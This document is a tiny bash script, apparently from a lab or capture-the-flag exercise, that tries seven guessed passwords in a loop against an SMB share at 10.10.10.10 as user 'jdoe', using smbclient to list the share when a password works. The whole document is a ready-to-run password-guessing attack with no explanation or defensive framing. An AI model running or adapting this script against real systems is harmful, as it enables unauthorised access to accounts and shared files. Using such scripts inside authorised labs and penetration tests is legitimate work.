#!/bin/bash
for p in a1 b2 c3 d4 e5 f6 Password1; do
  smbclient //10.10.10.10/Public -U "jdoe%$p" -c 'ls'
done
